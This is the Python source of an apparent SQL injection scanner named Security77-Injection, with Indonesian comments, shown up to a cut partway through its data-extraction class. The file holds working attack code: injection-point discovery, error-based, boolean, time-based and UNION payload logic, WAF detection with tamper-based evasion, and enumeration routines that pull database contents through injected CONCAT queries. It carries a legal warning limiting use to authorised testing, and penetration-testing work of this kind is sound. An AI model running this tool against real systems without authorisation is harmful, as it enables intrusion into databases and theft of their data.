#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Security77-Injection  --  engine inti (Python)
Fast + thorough SQL injection detection & assessment scanner.

Gabungan: kecepatan gaya psqli-pro (satu sesi HTTP keep-alive + threading,
bukan spawn curl per-request) dan ketelitian gaya sqlmap (error/boolean/
time/union + fingerprint DBMS + enumerasi).

PERINGATAN LEGAL
----------------
Alat ini HANYA untuk pengujian keamanan yang SAH: aset milik sendiri atau
target dengan IZIN TERTULIS (pentest/bug-bounty/lab/CTF). Penyalahgunaan
untuk mengakses sistem tanpa izin adalah ilegal. Tanggung jawab di pengguna.
"""

import argparse
import concurrent.futures as futures
import json
import os
import random
import re
import string
import sys
import time
import threading
import zipfile
import base64
import binascii
import mimetypes
from urllib.parse import urlsplit, urlunsplit, parse_qsl, unquote

try:
    import requests
    from requests.adapters import HTTPAdapter
    try:
        from urllib3.util.retry import Retry
    except Exception:  # pragma: no cover
        from requests.packages.urllib3.util.retry import Retry
    import urllib3
    urllib3.disable_warnings()
except Exception as e:  # pragma: no cover
    sys.stderr.write("[!] Butuh modul 'requests' (pip install requests)\n")
    raise

APP = "Security77-Injection"
VERSION = "1.0"
HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(HERE, "data")

# ----------------------------------------------------------------------------
# Warna terminal
# ----------------------------------------------------------------------------
class C:
    enabled = sys.stdout.isatty()
    N = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"
    BL = "\033[94m"; M = "\033[95m"; CY = "\033[96m"; W = "\033[97m"
    GR = "\033[90m"

    @classmethod
    def off(cls):
        for k in dir(cls):
            if k.isupper() and len(k) <= 2 or k in ("BL", "CY", "GR"):
                setattr(cls, k, "")

    @classmethod
    def c(cls, color, text):
        if not cls.enabled:
            return text
        return "%s%s%s" % (color, text, cls.N)


PRINT_LOCK = threading.Lock()


def out(msg=""):
    with PRINT_LOCK:
        sys.stdout.write(msg + "\n")
        sys.stdout.flush()


def ts():
    return C.c(C.GR, time.strftime("%H:%M:%S"))


def info(msg):   out("[%s] [%s] %s" % (ts(), C.c(C.CY, "info"), msg))
def good(msg):   out("[%s] [%s] %s" % (ts(), C.c(C.G, "VULN"), msg))
def warn(msg):   out("[%s] [%s] %s" % (ts(), C.c(C.Y, "warn"), msg))
def err(msg):    out("[%s] [%s] %s" % (ts(), C.c(C.R, "err "), msg))
def dbg(msg):
    if CONF.get("verbose"):
        out("[%s] [%s] %s" % (ts(), C.c(C.M, "dbg "), msg))


BANNER = r"""
 ____                       _ _         _____ _____
/ ___|  ___  ___ _   _ _ __(_) |_ _   _|___  |___  |
\___ \ / _ \/ __| | | | '__| | __| | | |  / /   / /
 ___) |  __/ (__| |_| | |  | | |_| |_| | / /   / /
|____/ \___|\___|\__,_|_|  |_|\__|\__, |/_/   /_/   INJECTION
                                  |___/   v%s
      fast + thorough SQLi scanner  |  pakai hanya untuk target berizin
""" % VERSION


USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:59.0) Gecko/20100101 Firefox/59.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
]

CONF = {}          # konfigurasi global (diisi dari argparse)
HEXDIG = set("0123456789abcdefABCDEF")
_SAFE = set(string.ascii_letters + string.digits + "-_.~")


# ----------------------------------------------------------------------------
# Loader data
# ----------------------------------------------------------------------------
def load_json(name, fallback):
    p = os.path.join(DATA, name)
    try:
        with open(p, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception as e:
        dbg("tidak bisa load %s (%s), pakai default bawaan" % (name, e))
        return fallback


ERRORS = load_json("errors.json", {"Generic": ["SQL syntax", "syntax error", "mysql_"]})
PAYLOADS = load_json("payloads.json", {})

# kompilasi regex error
ERR_RE = {}
for _dbms, _rl in ERRORS.items():
    if _dbms.startswith("_"):
        continue
    ERR_RE[_dbms] = [re.compile(r, re.I) for r in _rl]

# tamper
try:
    sys.path.insert(0, DATA)
    import tamper as TAMPER  # type: ignore
except Exception as e:
    TAMPER = None
    dbg("tamper.py tidak termuat: %s" % e)

WAF = load_json("waf.json", {"blocked": [], "vendors": {}})
WAF_BLOCKED_RE = [re.compile(re.escape(x), re.I) for x in WAF.get("blocked", [])]


# ----------------------------------------------------------------------------
# Dialek DBMS untuk enumerasi & blind
# ----------------------------------------------------------------------------
DIALECTS = {
    "MySQL": {
        "substr": "MID(({q}),{i},{n})",
        "ascii": "ASCII(MID(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"XPATH syntax error: '~?([^']*)'", r"~([^~'<]{1,60})~", r"Duplicate entry '([^']*?)1?' for key"],
    },
    "MariaDB": {"substr": "MID(({q}),{i},{n})", "ascii": "ASCII(MID(({q}),{i},1))",
                "length": "LENGTH(({q}))", "err_grep": [r"XPATH syntax error: '~?([^']*)'", r"~([^~'<]{1,60})~"]},
    "PostgreSQL": {
        "substr": "SUBSTRING(({q}) FROM {i} FOR {n})",
        "ascii": "ASCII(SUBSTRING(({q}) FROM {i} FOR 1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r'invalid input syntax for (?:type )?integer: "([^"]*)"',
                     r'invalid input syntax for (?:type )?numeric: "([^"]*)"',
                     r"~([^~'<]{1,120})~"],
    },
    "Microsoft SQL Server": {
        "substr": "SUBSTRING(({q}),{i},{n})",
        "ascii": "ASCII(SUBSTRING(({q}),{i},1))",
        "length": "LEN(({q}))",
        "err_grep": [r"converting the (?:varchar|nvarchar) value '([^']*)'",
                     r"Conversion failed when converting[^']*'([^']*)'",
                     r"~([^~'<]{1,120})~"],
    },
    "Oracle": {
        "substr": "SUBSTR(({q}),{i},{n})",
        "ascii": "ASCII(SUBSTR(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"~([^~'<]{1,120})~", r"ORA-\d+:[^\n]*?'([^']*)'"],
    },
    "SQLite": {
        "substr": "SUBSTR(({q}),{i},{n})",
        "ascii": "UNICODE(SUBSTR(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"~([^~'<]{1,120})~"],
    },
}
DIALECTS["Drizzle"] = DIALECTS["MySQL"]
DIALECTS["TiDB"] = DIALECTS["MySQL"]


def dialect_for(dbms):
    if not dbms:
        return DIALECTS["MySQL"]
    return DIALECTS.get(dbms, DIALECTS["MySQL"])


# ----------------------------------------------------------------------------
# Util
# ----------------------------------------------------------------------------
def rnd_int(a=1000, b=9999):
    return random.randint(a, b)


def rnd_str(n=6):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def to_hex(s):
    return "".join("%02x" % b for b in s.encode("utf-8", "surrogatepass"))


def smart_encode(v):
    """URL-encode nilai, biarkan sekuens %XX yang sudah ter-encode (hasil tamper)."""
    out_chars = []
    i = 0
    L = len(v)
    while i < L:
        c = v[i]
        if c == "%" and i + 2 < L and v[i + 1] in HEXDIG and v[i + 2] in HEXDIG:
            out_chars.append(v[i:i + 3]); i += 3; continue
        if c in _SAFE:
            out_chars.append(c)
        elif c == " ":
            out_chars.append("+")
        else:
            o = ord(c)
            if o < 128:
                out_chars.append("%%%02X" % o)
            else:
                out_chars.append("".join("%%%02X" % b for b in c.encode("utf-8")))
        i += 1
    return "".join(out_chars)


def build_query(pairs):
    return "&".join("%s=%s" % (smart_encode(k), smart_encode(v)) for k, v in pairs)


def normalize_text(t, limit=20000):
    """Normalisasi untuk perbandingan: buang angka/csrf/whitespace yang berubah-ubah."""
    if not t:
        return ""
    t = t[:limit]
    t = re.sub(r"\s+", " ", t)
    t = re.sub(r"0x[0-9a-fA-F]{6,}", "", t)
    t = re.sub(r"[0-9a-fA-F]{16,}", "", t)   # token/hash
    t = re.sub(r"\d{2,}", "", t)             # angka panjang (timestamp/id dinamis)
    t = re.sub(r"(?i)(csrf|token|nonce|time|date|session)[^<>&\"']{0,40}", "", t)
    return t


def ratio(a, b):
    try:
        from difflib import SequenceMatcher
        return SequenceMatcher(None, a, b).quick_ratio()
    except Exception:
        return 1.0 if a == b else 0.0


def extract_title(t):
    m = re.search(r"<title[^>]*>(.*?)</title>", t or "", re.I | re.S)
    return (m.group(1).strip()[:80]) if m else ""


def guess_ext_from_bytes(data):
    """Tebak ekstensi file dari magic bytes (awalan berkas)."""
    if not data:
        return ".bin"
    sigs = [
        (b"\xFF\xD8\xFF", ".jpg"),
        (b"\x89PNG\r\n\x1a\n", ".png"),
        (b"GIF87a", ".gif"),
        (b"GIF89a", ".gif"),
        (b"%PDF", ".pdf"),
        (b"PK\x03\x04", ".zip"),
        (b"\x1f\x8b\x08", ".gz"),
        (b"BM", ".bmp"),
        (b"\x00\x00\x01\x00", ".ico"),
        (b"\x00\x00\x02\x00", ".ico"),
        (b"\x49\x49\x2A\x00", ".tif"),
        (b"\x4D\x4D\x00\x2A", ".tif"),
        (b"\x1A\x45\xDF\xA3", ".mkv"),
        (b"\x4F\x67\x67\x53", ".ogg"),
        (b"\x00\x00\x00\x18\x66\x74\x79\x70", ".mp4"),
        (b"\x00\x00\x00\x20\x66\x74\x79\x70", ".mp4"),
        (b"\x52\x61\x72\x21\x1A\x07\x00", ".rar"),
        (b"\x37\x7A\xBC\xAF\x27\x1C", ".7z"),
        (b"\x25\x50\x44\x46", ".pdf"),
    ]
    for sig, ext in sigs:
        if data.startswith(sig):
            return ext
    return ".bin"


FILELIKE_NAMES = re.compile(
    r"(file|image|img|photo|picture|avatar|document|doc|pdf|blob|binary|data|content|"
    r"attachment|upload|thumb|icon|logo|banner|wallpaper|screenshot|sampul|gambar|berkas)",
    re.I,
)


# ----------------------------------------------------------------------------
# Response ringkas
# ----------------------------------------------------------------------------
class Resp:
    __slots__ = ("status", "text", "ntext", "length", "elapsed", "title", "headers", "ok")

    def __init__(self, status=0, text="", elapsed=0.0, headers=None, ok=True):
        self.status = status
        self.text = text or ""
        self.ntext = normalize_text(self.text)
        self.length = len(self.text)
        self.elapsed = elapsed
        self.title = extract_title(self.text)
        self.headers = headers or {}
        self.ok = ok


# ----------------------------------------------------------------------------
# Injection point
# ----------------------------------------------------------------------------
class Point:
    def __init__(self, place, name, value):
        self.place = place      # GET / POST / COOKIE / HEADER / URI
        self.name = name
        self.value = value

    def label(self):
        return "%s parameter '%s'" % (self.place, self.name)


# ----------------------------------------------------------------------------
# Requester: satu sesi, keep-alive, threading-friendly
# ----------------------------------------------------------------------------
class Requester:
    def __init__(self, url, method="GET", data=None, cookies=None, headers=None):
        parts = urlsplit(url)
        self.scheme = parts.scheme or "http"
        self.netloc = parts.netloc
        self.path = parts.path or "/"
        self.fragment = ""
        self.get_params = parse_qsl(parts.query, keep_blank_values=True)
        self.method = method.upper()
        self.post_params = parse_qsl(data, keep_blank_values=True) if data else []
        self.raw_data = data if (data and not self.post_params) else None
        if data and self.raw_data is None and "=" not in data:
            self.raw_data = data
        self.cookies = parse_qsl(cookies.replace(";", "&"), keep_blank_values=True) if cookies else []
        self.headers = dict(headers or {})
        self.uri_marker = "*" in (parts.path or "")

        self.session = requests.Session()
        retry = Retry(total=CONF.get("retries", 2), backoff_factor=0.2,
                      status_forcelist=[502, 503, 504], allowed_methods=None)
        ad = HTTPAdapter(pool_connections=CONF.get("threads", 10) + 2,
                         pool_maxsize=CONF.get("threads", 10) * 2 + 4, max_retries=retry)
        self.session.mount("http://", ad)
        self.session.mount("https://", ad)
        self.base_headers = {
            "User-Agent": CONF.get("user_agent") or USER_AGENTS[0],
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive",
        }
        if CONF.get("referer"):
            self.base_headers["Referer"] = CONF["referer"]
        self.base_headers.update(self.headers)
        self.proxies = {"http": CONF["proxy"], "https": CONF["proxy"]} if CONF.get("proxy") else None
        self.count = 0
        self._cnt_lock = threading.Lock()

    # -- daftar titik injeksi --
    def points(self):
        pts = []
        # marker '*' meng-override: hanya titik bertanda
        marked = []
        for k, v in self.get_params:
            if v.endswith("*") or "*" in v:
                marked.append(Point("GET", k, v))
        for k, v in self.post_params:
            if "*" in v:
                marked.append(Point("POST", k, v))
        if "*" in self.path:
            marked.append(Point("URI", "#uri", self.path))
        if marked:
            return marked

        for k, v in self.get_params:
            pts.append(Point("GET", k, v))
        if CONF.get("level", 1) >= 1:
            for k, v in self.post_params:
                pts.append(Point("POST", k, v))
        if CONF.get("level", 1) >= 2 or CONF.get("test_cookie"):
            for k, v in self.cookies:
                pts.append(Point("COOKIE", k, v))
        if CONF.get("level", 1) >= 3 and CONF.get("test_ua"):
            pts.append(Point("HEADER", "User-Agent", self.base_headers["User-Agent"]))
        # path .html / .php tanpa param (gaya psqli-pro)
        if not pts and not self.post_params:
            seg = self.path.rstrip("/").split("/")[-1]
            if re.search(r"\.(html?|php|asp|aspx|jsp)$", seg, re.I) or re.search(r"\d", seg):
                pts.append(Point("URI", "#path", self.path))
        return pts

    def send(self, point, injected_value, raw=False):
        """Kirim request dengan 'point' diganti 'injected_value'. Hasil: Resp."""
        enc = (lambda x: x) if raw else smart_encode
        get_params = list(self.get_params)
        post_params = list(self.post_params)
        cookies = list(self.cookies)
        headers = dict(self.base_headers)
        if CONF.get("random_agent"):
            headers["User-Agent"] = random.choice(USER_AGENTS)
        path = self.path

        def put(lst):
            res = []
            for k, v in lst:
                if k == point.name:
                    res.append((k, injected_value if raw else v))  # placeholder, fixed below
                else:
                    res.append((k, v))
            return res

        # Bangun query/body dgn penggantian yang benar (hormati encoding)
        def build(lst, target):
            chunks = []
            for k, v in lst:
                if target and k == point.name:
                    chunks.append("%s=%s" % (smart_encode(k), enc(injected_value)))
                else:
                    chunks.append("%s=%s" % (smart_encode(k), smart_encode(v)))
            return "&".join(chunks)

        query = build(get_params, point.place == "GET")
        body = None
        if self.method == "POST" or post_params or self.raw_data:
            if self.raw_data is not None:
                body = self.raw_data
                if point.place == "POST":
                    body = self.raw_data.replace("*", injected_value) if "*" in self.raw_data else self.raw_data
            else:
                body = build(post_params, point.place == "POST")

        if point.place == "COOKIE":
            cj = "; ".join("%s=%s" % (k, (enc(injected_value) if k == point.name else v)) for k, v in cookies)
            if cj:
                headers["Cookie"] = cj
        elif cookies:
            headers["Cookie"] = "; ".join("%s=%s" % (k, v) for k, v in cookies)

        if point.place == "HEADER":
            headers[point.name] = injected_value
        if point.place == "URI":
            if "*" in path:
                path = path.replace("*", enc(injected_value))
            else:
                path = path + enc(injected_value)

        url = urlunsplit((self.scheme, self.netloc, path, query, ""))
        method = "POST" if (body is not None and self.method == "POST") else self.method
        if body is not None and method == "GET":
            method = "POST"

        if CONF.get("delay"):
            time.sleep(CONF["delay"])

        with self._cnt_lock:
            self.count += 1
        try:
            t0 = time.time()
            r = self.session.request(
                method, url,
                data=body if method == "POST" else None,
                headers=headers,
                timeout=CONF.get("timeout", 20),
                allow_redirects=not CONF.get("no_redirect", False),
                verify=False,
                proxies=self.proxies,
            )
            el = time.time() - t0
            return Resp(r.status_code, r.text, el, dict(r.headers), ok=True)
        except requests.exceptions.Timeout:
            return Resp(0, "", CONF.get("timeout", 20), {}, ok=False)
        except Exception as e:
            dbg("request error: %s" % e)
            return Resp(0, "", 0.0, {}, ok=False)


# ----------------------------------------------------------------------------
# Deteksi error DBMS
# ----------------------------------------------------------------------------
def match_dbms_error(text):
    if not text:
        return None, None
    for dbms, regs in ERR_RE.items():
        if dbms == "Generic":
            continue
        for rg in regs:
            if rg.search(text):
                return dbms, rg.pattern
    for rg in ERR_RE.get("Generic", []):
        if rg.search(text):
            return "Generic", rg.pattern
    return None, None


def is_blocked(resp):
    if resp is None or not resp.ok:
        return False
    if resp.status in (403, 406, 419, 429, 501, 999):
        return True
    for rg in WAF_BLOCKED_RE:
        if rg.search(resp.text[:4000]):
            return True
    return False


def detect_waf_vendor(resp):
    if resp is None:
        return None
    hay = (resp.text[:6000] + " " + " ".join("%s:%s" % (k, v) for k, v in resp.headers.items())).lower()
    for vendor, sigs in WAF.get("vendors", {}).items():
        for s in sigs:
            if s.lower() in hay:
                return vendor
    return None


# ----------------------------------------------------------------------------
# Payload rendering
# ----------------------------------------------------------------------------
def render(template, prefix="", suffix="", rnd=None, rnd2=None, q="", sleep=None, cols="",
           marked="", delim="", strval=""):
    t = template
    if rnd is None:
        rnd = rnd_int()
    if rnd2 is None:
        rnd2 = rnd + rnd_int(1, 50)
    reps = {
        "[P]": prefix, "[S]": suffix, "[RND]": str(rnd), "[RND2]": str(rnd2),
        "[Q]": q, "[SLEEP]": str(sleep if sleep is not None else CONF.get("sleep", 5)),
        "[COLS]": cols, "[MARKEDCOLS]": marked, "[DELIM]": delim, "[STR]": strval or rnd_str(),
    }
    for k, v in reps.items():
        t = t.replace(k, v)
    return t


def apply_tamper(payload):
    tp = CONF.get("tamper")
    if tp and TAMPER:
        try:
            return TAMPER.apply_chain(payload, tp)
        except Exception as e:
            dbg("tamper gagal: %s" % e)
    return payload


def boundaries_for_level(level):
    bs = PAYLOADS.get("boundaries", [])
    sel = [b for b in bs if b.get("level", 1) <= level]
    return sel or bs


# ----------------------------------------------------------------------------
# Hasil deteksi per titik
# ----------------------------------------------------------------------------
class Finding:
    def __init__(self, point):
        self.point = point
        self.techniques = {}      # 'E'/'B'/'T'/'U'/'S' -> dict(prefix,suffix,payload,...)
        self.dbms = None

    def add(self, tech, **kw):
        self.techniques[tech] = kw

    def vulnerable(self):
        return bool(self.techniques)


TECH_NAME = {
    "B": "boolean-based blind",
    "E": "error-based",
    "U": "UNION query",
    "T": "time-based blind",
    "S": "stacked queries",
    "H": "heuristic (error/blank page)",
}


# ----------------------------------------------------------------------------
# Scanner inti
# ----------------------------------------------------------------------------
class Scanner:
    def __init__(self, req):
        self.req = req
        self.waf_vendor = None
        self.waf_on = False

    # ---- baseline & stabilitas ----
    def baseline(self, point):
        b1 = self.req.send(point, point.value)
        b2 = self.req.send(point, point.value)
        stab = ratio(b1.ntext, b2.ntext) if (b1.ok and b2.ok) else 1.0
        # waktu dasar
        times = [x.elapsed for x in (b1, b2) if x.ok]
        base_t = (sum(times) / len(times)) if times else 0.0
        return b1, stab, base_t

    # ---- heuristik: kutip tunggal -> error / blank page ----
    def heuristic(self, point, base):
        probes = PAYLOADS.get("heuristic_probes", ["'", "\"", "')"])
        found = None
        for p in probes:
            r = self.req.send(point, point.value + p)
            if not r.ok:
                continue
            if is_blocked(r):
                self.waf_on = True
                v = detect_waf_vendor(r)
                if v:
                    self.waf_vendor = v
                continue
            dbms, pat = match_dbms_error(r.text)
            # error hanya bermakna bila TIDAK ada di baseline
            if dbms and not match_dbms_error(base.text)[0]:
                return ("error", dbms, p, r)
            # blank page / perubahan drastis
            if base.status == 200 and (r.status >= 500 or
                                       (base.length > 200 and r.length < base.length * 0.35) or
                                       (base.length > 0 and r.length == 0)):
                found = ("blank", None, p, r)
        return found

    # ---- boolean-based ----
    def boolean(self, point, base, stab, prefix, suffix):
        thresh = max(0.90, stab - 0.02)
        for pair in PAYLOADS.get("boolean", []):
            rnd = rnd_int(); rnd2 = rnd
            while rnd2 == rnd:
                rnd2 = rnd_int()
            tp = apply_tamper(render(pair["true"], prefix, suffix, rnd=rnd, rnd2=rnd2))
            fp = apply_tamper(render(pair["false"], prefix, suffix, rnd=rnd, rnd2=rnd2))
            rt = self.req.send(point, point.value + tp)
            rf = self.req.send(point, point.value + fp)
            if not (rt.ok and rf.ok):
                continue
            if is_blocked(rt) or is_blocked(rf):
                self.waf_on = True
                continue
            s_bt = ratio(base.ntext, rt.ntext)   # true vs base -> harus mirip
            s_bf = ratio(base.ntext, rf.ntext)   # false vs base -> harus beda
            s_tf = ratio(rt.ntext, rf.ntext)     # true vs false -> harus beda
            cond = (s_bt >= thresh and (s_bt - s_bf) >= 0.06 and s_tf < 0.98)
            # dukungan: beda status / panjang
            cond = cond or (rt.status == base.status and rf.status != base.status and rf.status != 0)
            if cond:
                # konfirmasi ulang untuk menekan false-positive pada halaman dinamis
                rt2 = self.req.send(point, point.value + tp)
                s_bt2 = ratio(base.ntext, rt2.ntext)
                if s_bt2 >= thresh:
                    return dict(prefix=prefix, suffix=suffix, payload=point.value + tp,
                                true=tp, false=fp, s_bt=round(s_bt, 3), s_bf=round(s_bf, 3))
        return None

    # ---- error-based (vektor extractvalue/updatexml/cast dll) ----
    def error_based(self, point, base, prefix, suffix, dbms_hint=None):
        baseline_dbms = match_dbms_error(base.text)[0]
        edict = PAYLOADS.get("error", {})
        order = []
        if dbms_hint and dbms_hint in edict:
            order.append(dbms_hint)
        order += [d for d in edict.keys() if d not in order]
        for dbms in order:
            for tmpl in edict[dbms]:
                q = "SELECT %d" % rnd_int()
                pl = apply_tamper(render(tmpl, prefix, suffix, q=q))
                r = self.req.send(point, point.value + pl)
                if not r.ok or is_blocked(r):
                    if r.ok and is_blocked(r):
                        self.waf_on = True
                    continue
                d2, pat = match_dbms_error(r.text)
                if d2 and d2 != "Generic" and d2 != baseline_dbms:
                    return dict(prefix=prefix, suffix=suffix, payload=point.value + pl,
                                template=tmpl, dbms=d2, pattern=pat)
                if d2 == "Generic" and not baseline_dbms:
                    return dict(prefix=prefix, suffix=suffix, payload=point.value + pl,
                                template=tmpl, dbms=dbms, pattern=pat, weak=True)
        return None

    # ---- time-based (diferensial) ----
    def time_based(self, point, base_t, prefix, suffix, dbms_hint=None):
        tdict = PAYLOADS.get("time", {})
        order = []
        if dbms_hint and dbms_hint in tdict:
            order.append(dbms_hint)
        order += [d for d in tdict.keys() if d not in order]
        T1 = max(2, CONF.get("sleep", 5))
        T2 = min(T1 * 2, 14)              # delay kedua jelas berbeda utk konfirmasi
        if base_t >= T1 * 0.6:
            dbg("baseline lambat (%.2fs), time-based tidak andal" % base_t)
            return None
        for dbms in order:
            for tmpl in tdict[dbms]:
                pl = apply_tamper(render(tmpl, prefix, suffix, sleep=T1))
                r = self.req.send(point, point.value + pl)
                if not r.ok or r.elapsed < T1 * 0.85:
                    continue
                # konfirmasi: delay 2x harus ikut naik (menolak endpoint yg kebetulan lambat)
                pl2 = apply_tamper(render(tmpl, prefix, suffix, sleep=T2))
                r2 = self.req.send(point, point.value + pl2)
                if r2.ok and r2.elapsed >= T2 * 0.85 and (r2.elapsed - r.elapsed) >= T1 * 0.6:
                    return dict(prefix=prefix, suffix=suffix, payload=point.value + pl,
                                template=tmpl, dbms=dbms, delay=T1)
        return None

    # ---- union-based ----
    def union_based(self, point, base, prefix, suffix, dbms_hint=None):
        u = PAYLOADS.get("union", {})
        maxcols = u.get("max_columns", 20)
        ob = u.get("orderby", "[P] ORDER BY [N][S]")
        # hitung kolom via ORDER BY
        ncols = None
        last_ok = None
        for n in range(1, maxcols + 1):
            pl = apply_tamper(ob.replace("[P]", prefix).replace("[S]", suffix).replace("[N]", str(n)))
            r = self.req.send(point, point.value + pl)
            if not r.ok:
                break
            d, _ = match_dbms_error(r.text)
            changed = (r.status != base.status) or (ratio(base.ntext, r.ntext) < 0.95) or d
            if d or (base.status < 500 and r.status >= 500):
                ncols = last_ok
                break
            last_ok = n
        if not ncols and last_ok:
            ncols = last_ok
        # fallback: brute UNION SELECT NULL..
        tried = []
        if ncols:
            tried = [ncols]
        tried += [c for c in range(1, min(maxcols, 12) + 1) if c not in tried]
        mark = rnd_str(5).upper()
        for n in tried:
            cols = ",".join(["NULL"] * n)
            # taruh marker di tiap posisi utk cari kolom tampil
            for pos in range(n):
                parts = ["NULL"] * n
                parts[pos] = "0x" + to_hex("S77%sS77" % mark)
                pl = apply_tamper(render(u.get("union_null", "[P] UNION ALL SELECT [COLS][S]"),
                                         prefix, suffix, cols=",".join(parts)))
                r = self.req.send(point, point.value + pl)
                if not r.ok or is_blocked(r):
                    continue
                if ("S77%sS77" % mark) in r.text:
                    return dict(prefix=prefix, suffix=suffix, cols=n, vis=pos + 1,
                                payload=point.value + pl, dbms=dbms_hint)
            # kadang marker direfleksikan apa adanya tanpa hex-decode: coba string polos
        return None

    # ---------- orchestration per titik ----------
    def scan_point(self, point):
        techs = set(CONF.get("technique", "BEUTS"))
        info("menguji %s" % C.c(C.W, point.label()))
        base, stab, base_t = self.baseline(point)
        if not base.ok:
            err("tidak ada respons untuk baseline, lewati titik ini")
            return None
        dbg("baseline status=%s len=%s stab=%.3f time=%.2fs title=%r" %
            (base.status, base.length, stab, base_t, base.title))
        if stab < 0.86:
            warn("halaman cukup dinamis (stabilitas %.2f) — boolean dilonggarkan, andalkan error/time" % stab)

        finding = Finding(point)
        dbms_hint = CONF.get("dbms")

        # Fase 0: heuristik cepat (blank page / error kutip)
        h = self.heuristic(point, base)
        if h:
            kind, dbms, probe, r = h
            if kind == "error":
                finding.dbms = dbms_hint or dbms
                good("%s tampaknya INJECTABLE — muncul error %s saat disisipkan %r" %
                     (point.label(), C.c(C.Y, dbms), probe))
            else:
                warn("%s: halaman berubah drastis/blank saat disisipkan %r (kandidat kuat)" %
                     (point.label(), probe))

        lvl = CONF.get("level", 1)
        bnds = boundaries_for_level(lvl)
        if CONF.get("prefix") is not None or CONF.get("suffix") is not None:
            bnds = [{"prefix": CONF.get("prefix", ""), "suffix": CONF.get("suffix", "-- -")}]

        quick_stop = not CONF.get("thorough")

        # Fase 1: error-based (paling cepat & akurat) — paralel antar boundary
        if "E" in techs:
            res = self._parallel_boundaries(
                bnds, lambda b: self.error_based(point, base, b["prefix"], b["suffix"], finding.dbms or dbms_hint))
            if res:
                finding.add("E", **res)
                finding.dbms = finding.dbms or res.get("dbms")
                good("%s rentan: %s (%s) prefix=%r suffix=%r" %
                     (point.label(), C.c(C.G, TECH_NAME["E"]), C.c(C.Y, res.get("dbms")),
                      res["prefix"], res["suffix"]))

        # Fase 2: boolean-based
        if "B" in techs and (CONF.get("thorough") or "E" not in finding.techniques):
            res = self._parallel_boundaries(
                bnds, lambda b: self.boolean(point, base, stab, b["prefix"], b["suffix"]))
            if res:
                finding.add("B", **res)
                good("%s rentan: %s prefix=%r suffix=%r (sim true=%.2f/false=%.2f)" %
                     (point.label(), C.c(C.G, TECH_NAME["B"]), res["prefix"], res["suffix"],
                      res["s_bt"], res["s_bf"]))

        # Fase 3: union-based
        if "U" in techs and (CONF.get("thorough") or not finding.vulnerable()):
            for b in bnds:
                res = self.union_based(point, base, b["prefix"], b["suffix"], finding.dbms or dbms_hint)
                if res:
                    finding.add("U", **res)
                    good("%s rentan: %s — %d kolom, kolom tampil #%d" %
                         (point.label(), C.c(C.G, TECH_NAME["U"]), res["cols"], res["vis"]))
                    break

        # Fase 4: time-based (sekuensial utk akurasi timing)
        if "T" in techs and (CONF.get("thorough") or not finding.vulnerable()):
            for b in bnds:
                res = self.time_based(point, base_t, b["prefix"], b["suffix"], finding.dbms or dbms_hint)
                if res:
                    finding.add("T", **res)
                    finding.dbms = finding.dbms or res.get("dbms")
                    good("%s rentan: %s (%s) delay=%ss" %
                         (point.label(), C.c(C.G, TECH_NAME["T"]), C.c(C.Y, res.get("dbms")), res["delay"]))
                    break

        if finding.vulnerable():
            return finding
        if h and h[0] == "blank":
            # simpan sbg kandidat heuristik meski teknik presisi gagal
            finding.add("H", prefix="", suffix="", payload=point.value + h[2], note="blank/err page")
            return finding
        info("%s tidak terbukti rentan" % point.label())
        return None

    def _parallel_boundaries(self, bnds, fn):
        th = CONF.get("threads", 10)
        if th <= 1 or len(bnds) <= 1:
            for b in bnds:
                try:
                    r = fn(b)
                except Exception as e:
                    dbg("boundary error: %s" % e); r = None
                if r:
                    return r
            return None
        with futures.ThreadPoolExecutor(max_workers=min(th, len(bnds))) as ex:
            futs = {ex.submit(fn, b): b for b in bnds}
            result = None
            for f in futures.as_completed(futs):
                try:
                    r = f.result()
                except Exception as e:
                    dbg("boundary thread error: %s" % e); r = None
                if r and result is None:
                    result = r
                    for other in futs:
                        other.cancel()
            return result


# ----------------------------------------------------------------------------
# Enumerasi (setelah kerentanan dikonfirmasi) — bukti & asesmen
# ----------------------------------------------------------------------------
class Enumerator:
    def __init__(self, req, finding, dbms):
        self.req = req
        self.f = finding
        self.point = finding.point
        self.dbms = dbms or "MySQL"
        self.dia = dialect_for(self.dbms)
        self.enum_q = PAYLOADS.get("enum_queries", {}).get(self.dbms,
                    PAYLOADS.get("enum_queries", {}).get("MySQL", {}))

    # --- pilih metode baca terbaik ---
    def fetch(self, query):
        if "U" in self.f.techniques:
            v = self._via_union(query)
            if v is not None:
                return v
        if "E" in self.f.techniques:
            v = self._via_error(query)
            if v is not None:
                return v
        if "B" in self.f.techniques:
            return self._via_blind_bool(query)
        if "T" in self.f.techniques:
            return self._via_blind_time(query)
        return None

    def _via_union(self, query):
        u = self.f.techniques["U"]
        n = u["cols"]; vis = u["vis"] - 1
        mark1 = "S77x" + rnd_str(3)
        mark2 = rnd_str(3) + "x77S"
        parts = ["NULL"] * n
        inner = "CONCAT(0x%s,(%s),0x%s)" % (to_hex(mark1), query, to_hex(mark2))
        if self.dbms in ("PostgreSQL", "Oracle"):
            inner = "'%s'||(%s)||'%s'" % (mark1, query, mark2)
        parts[vis] = inner
